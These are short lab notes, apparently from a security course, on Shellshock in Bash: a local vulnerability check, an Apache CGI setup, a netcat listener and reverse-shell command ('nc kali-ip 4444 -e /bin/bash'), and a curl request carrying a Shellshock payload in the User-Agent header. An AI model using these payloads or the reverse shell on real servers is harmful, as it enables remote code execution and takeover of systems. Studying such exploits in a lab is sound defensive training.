# How to tell if a target is vulnerable:

$ var_function=‘() { echo ‘shellshock-example’;}'
$ echo $var_function
() { echo shellshock-example;}    Displays variable as string
$ var_function=‘() { echo ‘shellshock-example’;}'
$ echo $var_function
() { echo shellshock-example;}    Displays variable as string
$ export var_function 
$ bash
bash-3.2$ var_function
shellshock-example

# TO Set up a CGI on Apache 2:

In /etc/apache2/apache2.conf

ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/
<Directory "/usr/lib/cgi-bin">
Options +ExecCGI
AddHandler cgi-script .cgi
Options FollowSymLinks
</Directory>

Make a cgi file and add into /usr/lib/cgi-bin
#!/bin/bash
echo "Content-type: text/plain" 
echo 
echo "The Time is:"
date


Set up a remote shell
on kali box set up listening port with

nc -lvnp [port]

Open shell
nc kali-ip 4444 -e /bin/bash

To run a command via curl do the following:

curl -v [http://192.168.160.129/cgi-bin/sec335.cgi -A "() { test;};/bin/ping -c3 192.168.160.128"
